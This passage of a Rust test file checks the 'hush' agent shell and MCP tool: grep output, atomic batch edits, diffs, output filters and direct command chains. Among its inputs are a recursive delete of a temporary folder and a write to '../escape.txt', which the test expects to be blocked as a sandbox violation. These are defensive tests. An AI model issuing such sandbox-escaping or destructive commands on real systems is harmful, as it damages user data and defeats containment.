        StatRecord { ts: now.clone(), command: "cat b.rs".into(), raw_bytes: 200, out_bytes: 200, filter: "builtin.js".into(), exit_code: 0, source: "mcp".into(), batch_steps: 0, op: "cat".into(), files: vec![f2.clone()] },
        StatRecord { ts: now, command: "hush_edit".into(), raw_bytes: 50, out_bytes: 50, filter: "hush_edit".into(), exit_code: 0, source: "mcp".into(), batch_steps: 0, op: "edit".into(), files: vec![f2] },
    ];
    let jsonl = recs.iter().map(|r| serde_json::to_string(r).unwrap()).collect::<Vec<_>>().join("\n");
    let (_, st_val) = run_stats_from_content(&jsonl, 7).unwrap();
    assert_eq!(st_val["grep_edit_calls_saved"], 1, "only direct grep_def->edit without cat should count: {}", st_val);
    assert_eq!(st_val["tool_calls_saved"], 1);
    assert_eq!(st_val["tool_calls_actual"], 4);
    assert_eq!(st_val["tool_calls_total"], 5);

    // 4. Long symbol (> maxLines=80): map shows true L1-L95, grep truncates at L80 with explicit continuation hint
    let mut long_fn = String::from("pub fn mega_handler() -> usize {\n");
    for i in 1..=93 {
        long_fn.push_str(&format!("    let v{} = {};\n", i, i));
    }
    long_fn.push_str("}\n");
    fs::write(dir.join("long.rs"), &long_fn).unwrap();

    let (map_out, _) = build_repo_map(&ctx, "long.rs", 10, 10).unwrap();
    assert!(map_out.contains("L1-L95 [fn]: pub fn mega_handler() -> usize"), "map should show true end L95, got:\n{}", map_out);

    let mut glong = GrepOptions::default();
    glong.pattern = "mega_handler".into();
    glong.path = "long.rs".into();
    glong.kind = "fn".into();
    let (gl_out, _) = grep_search(&ctx, &glong).unwrap();
    assert!(gl_out.contains("@@ long.rs:1-80 / 95 (match: L1) @@"), "got:\n{}", gl_out);
    assert!(
        gl_out.contains("... [truncated: symbol continues to L95 (15 more lines)]"),
        "expected maxLines continuation hint, got:\n{}",
        gl_out
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_surface_mode_and_batch_edit_replace() {
    use hush::args::{
        find_command, format_command_help, format_global_help, mcp_prop_from_flag, SurfaceMode,
        CMD_CD, CMD_EDIT, CMD_JOBS, CMD_RUN, GLOBAL_FLAGS,
    };
    use hush::fs_ops::{edit_file_batch_replace, format_edit_compact_summary, ReplaceEdit};

    // 1. SurfaceMode helpers and CLI help/parse filtering
    assert!(SurfaceMode::Both.supports_shell() && SurfaceMode::Both.supports_mcp());
    assert!(SurfaceMode::Shell.supports_shell() && !SurfaceMode::Shell.supports_mcp());
    assert!(!SurfaceMode::Mcp.supports_shell() && SurfaceMode::Mcp.supports_mcp());

    // MCP-only commands are invisible to CLI discovery & global help
    assert!(find_command("cd").is_none());
    assert!(find_command("jobs").is_none());
    assert!(CMD_CD.parse(&[]).is_err());
    assert!(CMD_JOBS.parse(&[]).is_err());
    let ghelp = format_global_help();
    assert!(!ghelp.contains("\n    cd "));
    assert!(!ghelp.contains("\n    jobs "));

    // MCP-only flags do not leak into CLI help and are rejected by CLI parser
    let edit_help = format_command_help(&CMD_EDIT);
    assert!(!edit_help.contains("--edits"), "CLI edit help must not leak --edits:\n{}", edit_help);
    assert!(!edit_help.contains("--diff"), "CLI edit help must not leak --diff:\n{}", edit_help);
    assert!(edit_help.contains("--stat") && edit_help.contains("--unescape"));
    let err_edits = CMD_EDIT.parse(&["--edits".into(), "[]".into(), "a.rs".into()]).unwrap_err();
    assert!(err_edits.message.contains("unknown flag '--edits'"), "got: {}", err_edits.message);
    let err_diff = CMD_EDIT.parse(&["--diff".into(), "a.rs".into()]).unwrap_err();
    assert!(err_diff.message.contains("unknown flag '--diff'"), "got: {}", err_diff.message);

    let run_help = format_command_help(&CMD_RUN);
    assert!(!run_help.contains("--background") && !run_help.contains("--wait-sec"));

    // Shell-only flags cannot be exposed via mcp_prop_from_flag
    assert!(std::panic::catch_unwind(|| mcp_prop_from_flag(GLOBAL_FLAGS, "--from-json", None)).is_err());
    assert!(std::panic::catch_unwind(|| mcp_prop_from_flag(CMD_EDIT.flags, "--unescape", None)).is_err());
    assert!(std::panic::catch_unwind(|| mcp_prop_from_flag(CMD_EDIT.flags, "--stat", None)).is_err());

    // MCP-only flags derive cleanly in mcp_prop_from_flag
    let edits_prop = mcp_prop_from_flag(CMD_EDIT.flags, "--edits", None);
    assert_eq!(edits_prop["type"], "array");
    let diff_prop = mcp_prop_from_flag(CMD_EDIT.flags, "--diff", None);
    assert_eq!(diff_prop["type"], "boolean");

    // 2. edit_file_batch_replace: atomic multi-edit with CRLF preservation + atomic rollback on failure
    let dir = temp_dir("batch_edit");
    let file_path = dir.join("sample.rs");
    let orig_content = "const A: i32 = 1;\r\nconst B: i32 = 2;\r\nconst C: i32 = 3;\r\nconst D: i32 = 4;\r\n";
    fs::write(&file_path, orig_content).unwrap();
    let ctx = ctx_for(&dir);

    // Atomic failure: 1st edit matches, 2nd fails -> file untouched on disk, details include edit_index + sha256 + nearby
    let fail_edits = [
        ReplaceEdit { old_text: "const A: i32 = 1;", new_text: "const A: i32 = 10;", replace_all: false },
        ReplaceEdit { old_text: "const C: i32 = 999;", new_text: "const C: i32 = 30;", replace_all: false },
    ];
    let err = edit_file_batch_replace(&ctx, "sample.rs", &fail_edits, None, false, false).unwrap_err();
    assert_eq!(err.code, "NOT_FOUND");
    assert!(err.message.contains("edits[1]"), "expected edits[1] in error: {}", err.message);
    let details = err.details.as_ref().expect("expected error details");
    assert_eq!(details["edit_index"], 1);
    assert!(details["sha256"].as_str().is_some_and(|s| s.len() == 64), "expected current file sha256 on failure: {}", details);
    assert_eq!(fs::read_to_string(&file_path).unwrap(), orig_content, "file must remain untouched on atomic failure");

    // Atomic success: 2 edits succeed, CRLF preserved, compact summary omits sha256
    let ok_edits = [
        ReplaceEdit { old_text: "const A: i32 = 1;", new_text: "const A: i32 = 10;", replace_all: false },
        ReplaceEdit { old_text: "const D: i32 = 4;", new_text: "const D: i32 = 40;", replace_all: false },
    ];
    let val = edit_file_batch_replace(&ctx, "sample.rs", &ok_edits, None, false, false).unwrap();
    assert_eq!(val["changed"], true);
    let after = fs::read_to_string(&file_path).unwrap();
    assert_eq!(after, "const A: i32 = 10;\r\nconst B: i32 = 2;\r\nconst C: i32 = 3;\r\nconst D: i32 = 40;\r\n");
    let summary = format_edit_compact_summary("sample.rs", &val);
    assert!(summary.starts_with("OK sample.rs (+2 -2 @ L1"), "got summary: {}", summary);
    assert!(!summary.contains("sha256"), "compact summary must not contain sha256: {}", summary);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_parse_mcp_args_budgets() {
    let dir = temp_dir("mcp_budget_args");
    let ctx = ctx_for(&dir);
    let def = hush::mcp::parse_mcp_args(&ctx, &[]).unwrap();
    assert_eq!(def.max_chars, 16384);
    assert_eq!(def.max_total_chars, 0);

    let custom = hush::mcp::parse_mcp_args(
        &ctx,
        &[
            "--max-chars".into(),
            "4096".into(),
            "--max-total-chars".into(),
            "9600".into(),
        ],
    )
    .unwrap();
    assert_eq!(custom.max_chars, 4096);
    assert_eq!(custom.max_total_chars, 9600);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_cat_out_of_range_eof_hint() {
    let dir = temp_dir("cat_eof");
    fs::write(dir.join("small.txt"), "a\nb\nc\n").unwrap();
    let ctx = ctx_for(&dir);
    let (out, val) = read_file_lines(&ctx, "small.txt:50-60", None, None, false).unwrap();
    assert_eq!(out, "(EOF: file has 3 lines)\n");
    assert_eq!(val["total_lines"], json!(3));
    assert_eq!(val["start_line"], json!(0));

    let (out2, _) = read_file_lines(&ctx, "small.txt", Some(10), Some(20), false).unwrap();
    assert_eq!(out2, "(EOF: file has 3 lines)\n");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_powershell_filter_preserves_cargo_compile_diagnostics() {
    let raw = [
        "   Compiling hush v2.0.55 (C:\\work\\hush)",
        "error[E0425]: cannot find value `missing_var` in this scope",
        "  --> src/main.rs:12:5",
        "   |",
        "12 |     missing_var",
        "   |     ^^^^^^^^^^^ not found in this scope",
        "",
        "test tests::foo ... FAILED",
        "error: could not compile `hush` (bin \"hush\") due to 1 previous error",
    ]
    .join("\n");
    let input = JsFilterInput {
        cmd: "pwsh -NoProfile -File scripts/dev-win.ps1 -Test".into(),
        stdout: raw.clone(),
        stderr: String::new(),
        lines: raw.lines().map(str::to_string).collect(),
        combined: raw,
        cwd: "C:\\work\\hush".into(),
        exit_code: 1,
        duration_ms: 500,
        builtin: false,
        max_chars: 16384,
    };
    let ps_js = EMBEDDED_JS_FILTERS
        .iter()
        .find(|(name, _)| *name == "powershell.js")
        .map(|(_, src)| *src)
        .expect("embedded powershell.js");
    let res = eval_single_js_filter("powershell.js", ps_js, &input, 500)
        .expect("powershell.js eval")
        .expect("powershell.js should match");
    assert!(res.text.contains("error[E0425]"), "missing error[E0425]:\n{}", res.text);
    assert!(res.text.contains("--> src/main.rs:12:5"), "missing --> location:\n{}", res.text);
    assert!(res.text.contains("FAILED"), "missing FAILED:\n{}", res.text);
}

#[test]
fn test_grep_multi_path_dedup_and_zero_match_hints() {
    let dir = temp_dir("grep_multi_zero");
    fs::create_dir_all(dir.join("dir1")).unwrap();
    fs::create_dir_all(dir.join("dir2")).unwrap();
    fs::create_dir_all(dir.join("dir3")).unwrap();
    fs::write(dir.join("dir1/a.rs"), "pub fn multi_needle() -> i32 { 1 }\n").unwrap();
    fs::write(dir.join("dir2/b.rs"), "fn call_it() { let _ = multi_needle(); }\n").unwrap();
    fs::write(dir.join("dir3/c.rs"), "fn other() { let _ = multi_needle(); }\n").unwrap();

    let ctx = ctx_for(&dir);

    // 1. Multi-path grep with duplicate dir & overlapping file path -> hits dir1 & dir2 once each, skips dir3
    let mut gopts = GrepOptions::default();
    gopts.pattern = "multi_needle".into();
    gopts.paths = vec!["dir1".into(), "dir2".into(), "dir1/a.rs".into(), "dir1".into()];
    gopts.explicit_context = true;
    gopts.context = 0;
    let (out, val) = grep_search(&ctx, &gopts).unwrap();
    assert_eq!(val["count"], 2, "expected 2 deduplicated matches, got:\n{}", out);
    assert!(out.contains("dir1/a.rs") || out.contains("dir1\\a.rs"), "missing dir1/a.rs:\n{}", out);
    assert!(out.contains("dir2/b.rs") || out.contains("dir2\\b.rs"), "missing dir2/b.rs:\n{}", out);
    assert!(!out.contains("c.rs"), "must not scan dir3:\n{}", out);

    // 2. Zero match without \| -> explicit (0 matches), no ERE hint
    let mut zopts = GrepOptions::default();
    zopts.pattern = "definitely_absent_token".into();
    zopts.paths = vec!["dir1".into(), "dir2".into()];
    let (zout, zval) = grep_search(&ctx, &zopts).unwrap();
    assert_eq!(zval["count"], 0);
    assert!(zout.contains("(0 matches)"), "expected (0 matches), got: {:?}", zout);
    assert!(!zout.contains("ERE regex"), "unexpected ERE hint: {:?}", zout);

    // 3. Zero match with BRE \| in regex mode -> (0 matches) + ERE hint
    let mut bre_opts = GrepOptions::default();
    bre_opts.pattern = "foo\\|bar".into();
    bre_opts.paths = vec!["dir1".into()];
    let (bre_out, bre_val) = grep_search(&ctx, &bre_opts).unwrap();
    assert_eq!(bre_val["count"], 0);
    assert!(bre_out.contains("(0 matches)"), "got: {:?}", bre_out);
    assert!(
        bre_out.contains("[hint: hush grep uses ERE regex — use '|' instead of '\\|' for alternation]"),
        "expected BRE \\| hint, got: {:?}",
        bre_out
    );

    // 4. Zero match with \| in fixed literal mode (-F) -> no ERE hint
    let mut fixed_opts = GrepOptions::default();
    fixed_opts.pattern = "foo\\|bar".into();
    fixed_opts.fixed = true;
    fixed_opts.paths = vec!["dir1".into()];
    let (fixed_out, fixed_val) = grep_search(&ctx, &fixed_opts).unwrap();
    assert_eq!(fixed_val["count"], 0);
    assert!(fixed_out.contains("(0 matches)"), "got: {:?}", fixed_out);
    assert!(!fixed_out.contains("ERE regex"), "fixed mode must not emit ERE hint: {:?}", fixed_out);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_edit_nearby_context_smart_anchor_skips_frequent_header() {
    use hush::error::format_edit_nearby_context;

    let dir = temp_dir("edit_smart_anchor");
    let mut src = String::new();
    for i in 0..12 {
        src.push_str(&format!("#[test]\nfn test_early_{}() {{\n    assert_eq!({}, {});\n}}\n\n", i, i, i));
    }
    src.push_str("#[test]\nfn test_target_func() {\n    let actual = compute(42);\n    assert_eq!(actual, 42);\n}\n");
    fs::write(dir.join("suite.rs"), &src).unwrap();

    let ctx = ctx_for(&dir);
    let old_text = "#[test]\nfn test_target_func() {\n    let actual = compute(999);\n    assert_eq!(actual, 999);\n}";
    let err = edit_file_replace(&ctx, "suite.rs", old_text, "// replaced", false, None, false, false).unwrap_err();
    assert_eq!(err.code, "NOT_FOUND");
    let formatted = format_edit_nearby_context(&err);
    assert!(formatted.contains("test_target_func"), "expected anchor near test_target_func, got:\n{}", formatted);
    assert!(!formatted.contains("test_early_0"), "must not anchor to first #[test], got:\n{}", formatted);

    // Fallback: no exact trimmed line match, but longest line shares 24-char prefix
    let old_fuzzy = "#[test]\nfn test_target_func_with_typo() {\n    let actual = compute(42); // extra comment\n}";
    let err2 = edit_file_replace(&ctx, "suite.rs", old_fuzzy, "// replaced", false, None, false, false).unwrap_err();
    let formatted2 = format_edit_nearby_context(&err2);
    assert!(formatted2.contains("compute(42)"), "expected fallback anchor near compute(42), got:\n{}", formatted2);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_unified_line_diff_large_span_patience_anchoring() {
    use hush::fs_ops::{format_edit_compact_summary, unified_line_diff};

    let old_lines: Vec<String> = (1..=1000).map(|i| format!("let v_{:04} = {};", i, i)).collect();
    let mut new_lines = old_lines.clone();
    new_lines[9] = "let v_0010 = 10_000;".into();
    new_lines[799] = "let v_0800 = 800_000;".into();
    let old_s = format!("{}\n", old_lines.join("\n"));
    let new_s = format!("{}\n", new_lines.join("\n"));

    let diff = unified_line_diff(&old_s, &new_s, 2);
    assert_eq!(diff.matches("@@ ").count(), 2, "expected 2 compact hunks, got:\n{}", diff);
    assert!(diff.contains("@@ -8,5 +8,5 @@"), "got:\n{}", diff);
    assert!(diff.contains("@@ -798,5 +798,5 @@"), "got:\n{}", diff);
    assert!(!diff.contains("-let v_0400"), "unchanged middle lines must not be marked deleted:\n{}", diff);

    let summary = format_edit_compact_summary("big.rs", &json!({ "changed": true, "diff": diff }));
    assert_eq!(summary, "OK big.rs (+2 -2 @ L10,L800)\n");
}

#[test]
fn test_script_header_hush_filter_directive_cargo_and_none() {
    let dir = temp_dir("script_filter_directive");
    fs::write(dir.join("build.ps1"), "# hush-filter: cargo\nWrite-Host 'hi'\n").unwrap();
    fs::write(dir.join("calc.ps1"), "# hush-filter: none\nWrite-Host 42\n").unwrap();
    fs::write(dir.join("build.sh"), "#!/usr/bin/env bash\n# hush-filter: cargo\ncargo test\n").unwrap();

    let raw_cargo = [
        "   Compiling hush v2.0.58",
        "running 3 tests",
        "test a ... ok",
        "test b ... ok",
        "test c ... ok",
        "test result: ok. 3 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.01s",
        r#"{"timestamp":"2026-12-27T00:00:00Z","event":"mcp_tool_denied_or_error"}"#,
    ]
    .join("\n");

    // 1. .ps1 with `# hush-filter: cargo` on line 1 routes to cargo.js
    let inp_ps1 = JsFilterInput {
        cmd: "pwsh -NoProfile -File build.ps1".into(),
        stdout: raw_cargo.clone(),
        stderr: String::new(),
        lines: raw_cargo.lines().map(str::to_string).collect(),
        combined: raw_cargo.clone(),
        cwd: dir.display().to_string(),
        exit_code: 0,
        duration_ms: 50,
        builtin: false,
        max_chars: 16384,
    };
    let out_ps1 = run_js_filters(&inp_ps1, &dir).expect("should match cargo.js");
    assert_eq!(out_ps1.filter_name, "cargo.js");
    assert!(out_ps1.text.contains("test result: ok. 3 passed"), "got:\n{}", out_ps1.text);
    assert!(!out_ps1.text.contains("mcp_tool_denied_or_error"), "got:\n{}", out_ps1.text);

    // 2. .sh with `# hush-filter: cargo` on line 2 (after shebang) routes to cargo.js
    let mut inp_sh = inp_ps1.clone();
    inp_sh.cmd = "bash build.sh".into();
    let out_sh = run_js_filters(&inp_sh, &dir).expect("should match cargo.js for .sh");
    assert_eq!(out_sh.filter_name, "cargo.js");

    // 3. .ps1 with `# hush-filter: none` bypasses all filters (returns None)
    let mut inp_none = inp_ps1;
    inp_none.cmd = "pwsh -File calc.ps1".into();
    assert!(run_js_filters(&inp_none, &dir).is_none(), "hush-filter: none must bypass filtering");

    // 4. cargo.js failure preserves Rust 1.85+ `thread '...' (TID) panicked at` + assertion diff
    let panic_raw = [
        "running 2 tests",
        "test test_ok ... ok",
        "test test_fail ... FAILED",
        "",
        "failures:",
        "",
        "---- test_fail stdout ----",
        "",
        "thread 'test_fail' (25652) panicked at tests\\mcp_tests.rs:1337:5:",
        "assertion `left == right` failed",
        "  left: 7",
        " right: 6",
        "note: run with `RUST_BACKTRACE=1`",
    ]
    .join("\n");
    let inp_fail = JsFilterInput {
        cmd: "cargo test".into(),
        stdout: panic_raw.clone(),
        stderr: String::new(),
        lines: panic_raw.lines().map(str::to_string).collect(),
        combined: panic_raw,
        cwd: dir.display().to_string(),
        exit_code: 101,
        duration_ms: 50,
        builtin: false,
        max_chars: 16384,
    };
    let out_fail = run_js_filters(&inp_fail, &dir).expect("cargo.js should match failure");
    assert_eq!(out_fail.filter_name, "cargo.js");
    assert!(out_fail.text.contains("panicked at tests"), "missing panicked at:\n{}", out_fail.text);
    assert!(out_fail.text.contains("left: 7"), "missing left:\n{}", out_fail.text);
    assert!(out_fail.text.contains("right: 6"), "missing right:\n{}", out_fail.text);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_grep_compact_multi_match_threshold_and_kind_tip() {
    let dir = temp_dir("grep_compact_multi");
    fs::write(
        dir.join("z_def.rs"),
        "pub fn shared_op(x: i32) -> i32 {\n    let y = x + 1;\n    y * 2\n}\n",
    )
    .unwrap();
    fs::write(
        dir.join("a_use1.rs"),
        "fn u1() {\n    let _ = shared_op(1);\n}\n",
    )
    .unwrap();
    fs::write(
        dir.join("b_use2.rs"),
        "fn u2() {\n    let _ = shared_op(2);\n}\n",
    )
    .unwrap();
    fs::write(
        dir.join("c_use3.rs"),
        "fn u3() {\n    let _ = shared_op(3);\n}\n",
    )
    .unwrap();

    let ctx = ctx_for(&dir);

    // 1. No kind passed + >2 matches (1 def + 3 refs = 4 chunks) -> compact grouped output, def file first, NO expansion, + kind tip
    let mut g_all = GrepOptions::default();
    g_all.pattern = "shared_op".into();
    let (out_all, _) = grep_search(&ctx, &g_all).unwrap();
    assert!(out_all.contains("@@ z_def.rs (1 match, first: L1) @@\n1|pub fn shared_op(x: i32) -> i32 {\n"), "got:\n{}", out_all);
    assert!(out_all.contains("@@ a_use1.rs (1 match, first: L2) @@\n2|    let _ = shared_op(1);\n"), "got:\n{}", out_all);
    assert!(!out_all.contains("let y = x + 1;"), "compact mode must not expand function body:\n{}", out_all);
    assert!(!out_all.contains("[fn]"), "must not include [fn] tag:\n{}", out_all);
    assert!(
        out_all.find("@@ z_def.rs").unwrap() < out_all.find("@@ a_use1.rs").unwrap(),
        "def file must still be sorted before ref files:\n{}",
        out_all
    );
    assert!(
        !out_all.contains("[tip:"),
        "grep compact output must not inject [tip:] noise:\n{}",
        out_all
    );

    // 2. Explicit kind='ref' + >2 matches (3 refs) -> compact grouped output, NO kind tip
    let mut g_ref = GrepOptions::default();
    g_ref.pattern = "shared_op".into();
    g_ref.kind = "ref".into();
    let (out_ref, _) = grep_search(&ctx, &g_ref).unwrap();
    assert!(out_ref.contains("@@ a_use1.rs (1 match, first: L2) @@"), "got:\n{}", out_ref);
    assert!(!out_ref.contains("z_def.rs"), "kind=ref should exclude def:\n{}", out_ref);
    assert!(!out_ref.contains("narrow matches with -k"), "must not show -k tip when kind was specified:\n{}", out_ref);

    // 3. Explicit kind='def' -> 1 match (<= 2) -> expanded full function body, no [fn] tag, no kind tip
    let mut g_def = GrepOptions::default();
    g_def.pattern = "shared_op".into();
    g_def.kind = "def".into();
    let (out_def, _) = grep_search(&ctx, &g_def).unwrap();
    assert!(out_def.contains("@@ z_def.rs:1-4 / 4 (match: L1) @@"), "got:\n{}", out_def);
    assert!(out_def.contains("let y = x + 1;"), "single def should expand:\n{}", out_def);
    assert!(!out_def.contains("[fn]"), "must not include [fn] tag:\n{}", out_def);
    assert!(!out_def.contains("narrow matches with -k"), "must not show -k tip:\n{}", out_def);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_default_filter_preserves_blank_lines_without_false_compression() {
    let dir = temp_dir("default_no_blank_collapse");
    let raw = "\nColA  ColB\n----  ----\n1     2\n\n\n";
    let res = denoise_command_output("echo table", raw, "", &dir.display().to_string(), 0, 10, "", 16384);
    assert!(!res.compressed, "blank-only lines must not falsely mark output as compressed:\n{}", res.text);
    assert!(!res.text.contains("[filtered by default.js"), "must not emit footer when nothing was filtered:\n{}", res.text);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_direct_exec_posix_builtins_pipeline_and_chain_headers() {
    use hush::shell::{compact_cmd_label, exec_direct_chain, format_direct_chain_output};

    let dir = temp_dir("direct_exec_chain");
    let ctx = ctx_for(&dir);

    // 1. POSIX builtins + && chain + pipeline without spawning pwsh
    let req = ShellExecRequest {
        command: "mkdir -p sub/a && echo \"hello $literal\" && ls sub && rm -rf sub".into(),
        shell: Some("direct".into()),
        cwd: None,
        env: HashMap::new(),
        timeout_sec: None,
    };
    let chain = exec_direct_chain(&ctx, &req, None).unwrap();
    assert_eq!(chain.exit_code, 0);
    assert_eq!(chain.steps.len(), 4);
    let formatted = format_direct_chain_output(&ctx, &chain, "cli", false);
    assert!(formatted.contains("[1] mkdir -p sub/a"), "got:\n{}", formatted);
    assert!(formatted.contains("[2] echo \"hello $literal\""), "got:\n{}", formatted);
    assert!(formatted.contains("hello $literal"), "must not expand $literal in direct mode:\n{}", formatted);
    assert!(formatted.contains("[3] ls sub"), "got:\n{}", formatted);
    assert!(formatted.contains("[4] rm -rf sub"), "got:\n{}", formatted);
    assert!(!dir.join("sub").exists(), "rm -rf sub should remove directory");

    // 2. Pipeline: builtin echo -> builtin grep
    fs::write(dir.join("lines.txt"), "alpha\nbeta_hit\ngamma\n").unwrap();
    let pipe_req = ShellExecRequest {
        command: "cat lines.txt | grep beta_hit".into(),
        shell: Some("direct".into()),
        cwd: None,
        env: HashMap::new(),
        timeout_sec: None,
    };
    let pchain = exec_direct_chain(&ctx, &pipe_req, None).unwrap();
    assert_eq!(pchain.exit_code, 0);
    assert!(pchain.steps[0].stdout.contains("beta_hit"), "got: {:?}", pchain.steps[0].stdout);

    // 3. compact_cmd_label collapses newlines and stops at token boundary within max_chars
    let long_cmd = format!("pwsh -NoProfile -Command \"\n{}\n\"", "x".repeat(120));
    let label = compact_cmd_label(&long_cmd, 80);
    assert!(label.chars().count() <= 80);
    assert!(label.ends_with("..."));
    assert!(!label.contains('\n'));
    assert!(!label.contains("xxx"), "should not split long token mid-word: {}", label);

    // 4. Redirections (> / >> / /dev/null), touch, wc, sort, uniq, and inline KEY=VAL env
    let redir_req = ShellExecRequest {
        command: "touch fresh.txt && echo b > list.txt && echo a >> list.txt && echo b >> list.txt && cat list.txt | sort | uniq -c && cat list.txt | wc -l && echo ignored > /dev/null".into(),
        shell: Some("direct".into()),
        cwd: None,
        env: HashMap::new(),
        timeout_sec: None,
    };
    let rchain = exec_direct_chain(&ctx, &redir_req, None).unwrap();
    assert_eq!(rchain.exit_code, 0);
    assert!(dir.join("fresh.txt").exists(), "touch should create fresh.txt");
    assert_eq!(rchain.steps[4].stdout.trim(), "1 a\n      2 b");
    assert_eq!(rchain.steps[5].stdout.trim(), "3");
    assert!(rchain.steps[6].stdout.is_empty(), ">/dev/null should discard stdout");

    // 4b. Inline per-stage KEY=VAL env propagation
    let env_cmd = if cfg!(windows) {
        "HUSH_INLINE_TEST=hello_env cmd /c echo %HUSH_INLINE_TEST%"
    } else {
        "HUSH_INLINE_TEST=hello_env sh -c 'echo $HUSH_INLINE_TEST'"
    };
    let env_req = ShellExecRequest {
        command: env_cmd.into(),
        shell: Some("direct".into()),
        cwd: None,
        env: HashMap::new(),
        timeout_sec: None,
    };
    let echain = exec_direct_chain(&ctx, &env_req, None).unwrap();
    assert_eq!(echain.exit_code, 0);
    assert_eq!(echain.steps[0].stdout.trim(), "hello_env");

    // 5. Redirection respects sandbox root
    let mut sb_ctx = ctx.clone();
    sb_ctx.sandbox_root = Some(dir.clone());
    sb_ctx.sandbox_policy = Some(hush::sandbox::SandboxPolicy::from_root(dir.clone(), &hush::sandbox::UserSandboxConfig::default()));
    let esc_req = ShellExecRequest {
        command: "echo x > ../escape.txt".into(),
        shell: Some("direct".into()),
        cwd: None,
        env: HashMap::new(),
        timeout_sec: None,
    };
    let esc_err = exec_direct_chain(&sb_ctx, &esc_req, None).unwrap_err();
    assert_eq!(esc_err.code, "SANDBOX_VIOLATION");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_powershell_short_clean_passthrough_and_feedback_sandbox_exemption() {
    use hush::feedback::check_feedback_sandbox;
    use hush::jsfilter::{eval_single_js_filter, run_js_filters, JsFilterInput, EMBEDDED_JS_FILTERS};

    let dir = temp_dir("pwsh_fb_fix");
    let vec_47: Vec<String> = (1..=47).map(|i| format!("{:4} src/file_{}.rs", i * 10, i)).collect();
    let lines_47 = vec_47.join("\n") + "\n";
    let input_47 = JsFilterInput {
        cmd: "pwsh -NoProfile -Command \"Get-ChildItem\"".into(),
        stdout: lines_47.clone(),
        stderr: String::new(),
        combined: lines_47,
        lines: vec_47,
        cwd: dir.display().to_string(),
        exit_code: 0,
        duration_ms: 50,
        builtin: false,
        max_chars: 9216,
    };
    let ps_js = EMBEDDED_JS_FILTERS
        .iter()
        .find(|(name, _)| *name == "powershell.js")
        .map(|(_, src)| *src)
        .expect("embedded powershell.js");
    // 47 non-empty lines and 100 non-empty lines: powershell.js returns output verbatim (within max_chars)
    let res_47 = eval_single_js_filter("powershell.js", ps_js, &input_47, 500).unwrap().unwrap();
    assert_eq!(res_47.text, input_47.combined);
    assert!(!res_47.truncated);

    let vec_100: Vec<String> = (1..=100).map(|i| format!("row {}", i)).collect();
    let lines_100 = vec_100.join("\n") + "\n";
    let input_100 = JsFilterInput {
        stdout: lines_100.clone(),
        combined: lines_100,
        lines: vec_100,
        ..input_47
    };
    let res_100 = eval_single_js_filter("powershell.js", ps_js, &input_100, 500).unwrap().unwrap();
    assert_eq!(res_100.text, input_100.combined);
    assert!(!res_100.truncated);

    // Default ~/.hush/feedback.jsonl is exempt from workspace sandbox; custom path outside sandbox is blocked
    let outside = dir.parent().unwrap().join("outside_feedback.jsonl");
    assert!(check_feedback_sandbox(Some(&dir), &outside, false).is_ok());
    let err = check_feedback_sandbox(Some(&dir), &outside, true).unwrap_err();
    assert_eq!(err.code, "SANDBOX_VIOLATION");
    assert!(check_feedback_sandbox(Some(&dir), &dir.join("inside.jsonl"), true).is_ok());

    // Duplicate value flags (including aliases) must fail explicitly instead of silently overwriting
    let dup_args: Vec<String> = vec![
        "--old-text", "A", "--new-text", "1", "--old-text", "B", "--new-text", "2", "f.txt",
    ]
    .into_iter()
    .map(String::from)
    .collect();
    let dup_err = hush::args::CMD_EDIT.parse(&dup_args).unwrap_err();
    assert_eq!(dup_err.code, "USAGE_ERROR");
    assert!(dup_err.message.contains("duplicate flag"), "got: {}", dup_err.message);

    let dup_alias: Vec<String> = vec!["--old-text", "A", "--old-string", "B", "f.txt"]
        .into_iter()
        .map(String::from)
        .collect();
    assert_eq!(hush::args::CMD_EDIT.parse(&dup_alias).unwrap_err().code, "USAGE_ERROR");

    // python.js preserves unittest FAIL: header and indented File "..." line
    let py_raw = "======================================================================\nFAIL: test_cap (test_checkout.TestSuite)\n----------------------------------------------------------------------\nTraceback (most recent call last):\n  File \"python/test_checkout.py\", line 42, in test_cap\n    self.assertEqual(compute_discount(5000, c), 500)\nAssertionError: 1000 != 500\n";
    let py_in = JsFilterInput {
        cmd: "python -m unittest discover -s python -v".into(),
        stdout: py_raw.into(),
        stderr: String::new(),
        combined: py_raw.into(),
        lines: py_raw.lines().map(str::to_string).collect(),
        cwd: dir.display().to_string(),
        exit_code: 1,
        duration_ms: 20,
        builtin: false,
        max_chars: 9216,
    };
    let py_out = run_js_filters(&py_in, &dir).unwrap();
    assert_eq!(py_out.filter_name, "python.js");
    assert!(py_out.text.contains("FAIL: test_cap"), "missing FAIL header:\n{}", py_out.text);
    assert!(py_out.text.contains("File \"python/test_checkout.py\""), "missing File line:\n{}", py_out.text);

    // node.js matches `node --test` and strips node:internal stack frames
    let node_raw = "✔ ok test (1ms)\n✖ bad test (1ms)\n  AssertionError [ERR_ASSERTION]: 41 !== 3\n      at TestContext.<anonymous> (app.test.js:19:10)\n      at Test.run (node:internal/test_runner/test:1402:25)\n      at async startSubtest (node:internal/test_runner/harness:387:3)\n";
    let node_in = JsFilterInput {
        cmd: "node --test node/test/app.test.js".into(),
        stdout: node_raw.into(),
        stderr: String::new(),
        combined: node_raw.into(),
        lines: node_raw.lines().map(str::to_string).collect(),
        cwd: dir.display().to_string(),
        exit_code: 1,
        duration_ms: 20,
        builtin: false,
        max_chars: 9216,
    };
    let node_out = run_js_filters(&node_in, &dir).unwrap();
    assert_eq!(node_out.filter_name, "node.js");
    assert!(node_out.text.contains("bad test"), "missing failing test:\n{}", node_out.text);
    assert!(!node_out.text.contains("node:internal/"), "should strip node:internal stack:\n{}", node_out.text);

    // dotnet.js matches `dotnet run`, aggregates CS0219 warnings, and preserves ALL program stdout on both exit=0 and exit!=0
